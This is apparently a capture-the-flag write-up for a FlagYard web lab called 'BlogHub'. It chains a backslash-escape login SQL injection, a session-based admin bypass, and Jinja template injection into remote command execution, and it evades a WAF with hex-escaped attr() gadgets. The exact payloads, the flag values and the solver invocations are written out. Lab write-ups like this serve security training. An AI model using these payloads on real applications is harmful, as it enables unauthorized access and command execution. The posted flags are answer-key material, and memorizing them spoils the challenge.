# BlogHub

## Category
Web (FlagYard training lab, medium, 160 pts)

## Summary
A community blog platform whose login does a **backslash SQL-injection break-out**, stores the
**raw posted username in the Flask session** alongside `is_admin:true`, and then renders an
admin-only "Create Blog" body through `render_template_string`. Chaining those three gives
server-side template injection; a small WAF rejects `_`, `__init__`, `.popen(`, `.read(` and the
literal token `flag`, which is bypassed with Jinja string escapes plus the `attr()` filter
(`attr("\x5f\x5finit\x5f\x5f")` → `__init__`). The resulting `os.popen()` RCE reads `DYN_FLAG`
out of the process environment.

**Flag (this instance): `FlagY{93e5ad29376693fcc4eb415e33867cfe}`** — per-instance. The public
writeup's value (`FlagY{d7e0d61a9d8c729ef52e5278d1c9f264}`) belongs to a different instance and
does not apply here; the live value was re-read three independent ways (see Verification).

## Steps

1. **Recon.** `GET /` → `<title>BlogHub</title>`, links `/login` `/register`. Anonymous `/blog`
   is the public feed. `POST /register` creates ordinary users. Server: Flask + waitress, MySQL.
2. **Login SQLi (backslash break-out).** The handler builds
   `username='<user>' AND password='<pass>'`; posting `username=\` makes MySQL treat the quote
   after the backslash as escaped, so the *password* value becomes live SQL:
   ```http
   POST /login
   username=\
   password= OR 1=1 ORDER BY id LIMIT 1#
   ```
   → authenticated as the seeded admin row (`id=1`). Note the app returns the *raw posted*
   username in the session, not the DB username.
3. **Authorization bypass via session claim.** With `is_admin:true` in the session the feed
   renders the admin **Create Blog** nav entry (`/home`) even though the stricter `/admin` gate
   (which compares `session.username` against the real admin username) still rejects.
4. **SSTI sink.** `POST /home` with `title=probe&body={{7*7}}` → **49** appears in the feed:
   `render_template_string` on unsanitised input.
5. **WAF bypass.** Rejected tokens: `_`, `__init__`, `.popen(`, `.read(`, and the literal `flag`
   (case-insensitive). Jinja string literals accept hex escapes the filter never sees, and
   `attr()` accepts the attribute name as a string, so the whole gadget can be written with no
   underscore and no dot-call:
   ```jinja
   {{cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("os")|attr("\x70open")("env")|attr("\x72ead")()}}
   ```
6. **RCE → flag.** `os.popen("env")` output lands in the feed: `DYN_FLAG=FlagY{93e5ad29376693fcc4eb415e33867cfe}`.
   Because the WAF blocks the word `flag`, `printenv DYN_FLAG` and `cat /app/fla[g].txt` return
   nothing — `env | grep DYN` slips through. `/app/flag.txt` (40 B, `nobody:nogroup`, written at
   container start) holds the same value.

## Verification
The live instance was exercised step by step (`recon_stepwise.py`) and the flag re-read three
independent ways in fresh sessions (`verify_flag.py`, `probe_waf.py`):

| read | command | result |
|---|---|---|
| 1 | `env` | `DYN_FLAG=FlagY{93e5ad29376693fcc4eb415e33867cfe}` |
| 2 | `env \| grep DYN` | same |
| 3 | `env \| sort \| head -30` | same, plus `MYSQL_DATABASE=ctf`, `PWD=/app`, `_=/usr/local/bin/waitress-serve` |

RCE proven real with ordinary system output, not just a flag-shaped string: `id` →
`uid=1000 gid=1000 groups=1000`, `uname -a` → `Linux app 5.10.134-18.0.1.lifsea8.x86_64`,
`ls /` → full root listing, `cat /etc/hostname` → `debuerreotype`, `ls -la /app` →
`app.py`, `flag.txt`, `run`.

## Reproduce
```bash
cd FLAG_YARD/BlogHub
python3 recon_stepwise.py http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com   # chain, step by step
python3 solve_bloghub_local.py http://<host>                                              # login SQLi -> SSTI -> env -> flag
python3 verify_flag.py http://<host>                                                      # independent re-reads + RCE proof
python3 probe_waf.py http://<host>                                                        # which commands the WAF lets through
```
Public solver kept for reference in `extracted/solve_bloghub.py` (same chain; its hard-coded flag
is from another instance).

## Techniques
`BackslashLoginSqliBreakout` · `SessionClaimAuthorizationBypass` · `JinjaSstiRce` ·
`HexEscapeAttrWafBypass` (read `env`/`DYN_FLAG` when the literal `flag` is filtered).

## Flag
FlagY{93e5ad29376693fcc4eb415e33867cfe}
